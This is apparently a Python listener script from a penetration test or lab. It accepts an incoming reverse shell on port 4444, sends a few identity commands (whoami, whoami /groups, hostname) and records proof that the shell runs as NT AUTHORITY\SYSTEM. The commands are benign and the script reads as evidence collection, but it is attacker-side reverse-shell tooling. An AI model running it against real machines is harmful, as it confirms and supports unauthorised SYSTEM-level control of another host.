#!/usr/bin/env python3
"""Accept one short-lived SYSTEM reverse shell and run a fixed benign command sequence."""
import argparse, json, socket, time
from datetime import datetime, timezone
from pathlib import Path

PROMPT=b'RAVEN_SHELL_PROMPT>'

def recv_until(conn, token, timeout, aggregate):
    end=time.time()+timeout; data=b''
    while token not in data:
        left=end-time.time()
        if left<=0: raise TimeoutError(f'timed out waiting for {token!r}; got {data[-300:]!r}')
        conn.settimeout(left)
        chunk=conn.recv(4096)
        if not chunk: raise EOFError('peer closed before marker')
        data+=chunk; aggregate.extend(chunk)
    return data.decode('utf-8','replace')

def main():
    ap=argparse.ArgumentParser(); ap.add_argument('--host',default='10.30.1.145'); ap.add_argument('--port',type=int,default=4444); ap.add_argument('--nonce',required=True); ap.add_argument('--timeout',type=int,default=120); ap.add_argument('--evidence',required=True)
    a=ap.parse_args(); out=Path(a.evidence); out.parent.mkdir(parents=True,exist_ok=True)
    record={'at':datetime.now(timezone.utc).isoformat(),'mode':'system-reverse-shell-listener','bind_host':a.host,'port':a.port,'nonce':a.nonce,'connected':False,'checks':{}}
    srv=socket.socket(socket.AF_INET,socket.SOCK_STREAM); srv.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1); srv.bind((a.host,a.port)); srv.listen(1); srv.settimeout(a.timeout)
    print(json.dumps({'listening':a.host,'port':a.port,'nonce':a.nonce}),flush=True)
    conn=None; transcript=bytearray()
    try:
        conn,addr=srv.accept(); record['connected']=True; record['peer']=addr[0]; record['peer_port']=addr[1]
        banner=recv_until(conn,b'RAVEN_SHELL_READY>',20,transcript); record['banner']=banner
        cmds=['whoami','whoami /groups','hostname','echo RAVEN_SYSTEM_SHELL_CONFIRMED_'+a.nonce]
        rows=[]
        for cmd in cmds:
            conn.sendall((cmd+'\r\n').encode()); seg=recv_until(conn,PROMPT,15,transcript)
            rows.append({'command':cmd,'response':seg})
        conn.sendall(b'exit\r\n')
        record['commands']=rows
        joined='\n'.join(r['response'] for r in rows)
        low=joined.lower()
        record['checks']={
            'banner_nonce': a.nonce in banner,
            'system_identity': 'nt authority\\system' in low,
            'administrators_group': 'builtin\\administrators' in low,
            'system_mandatory_level': 'system mandatory level' in low,
            'confirmation_marker': ('raven_system_shell_confirmed_'+a.nonce.lower()) in low,
        }
        record['passed']=all(record['checks'].values())
        record['transcript']=transcript.decode('utf-8','replace')
        out.write_text(json.dumps(record,indent=2,sort_keys=True)+'\n')
        print(json.dumps({'connected':True,'peer':record['peer'],'checks':record['checks'],'passed':record['passed'],'evidence':str(out)},sort_keys=True),flush=True)
        return 0 if record['passed'] else 1
    except Exception as e:
        record['error']=type(e).__name__+': '+str(e)[:800]
        record['transcript']=transcript.decode('utf-8','replace')
        out.write_text(json.dumps(record,indent=2,sort_keys=True)+'\n')
        print(json.dumps({'connected':record['connected'],'error':record['error'],'evidence':str(out)},sort_keys=True),flush=True)
        return 2
    finally:
        try:
            if conn: conn.close()
        except Exception: pass
        srv.close()
if __name__=='__main__': raise SystemExit(main())
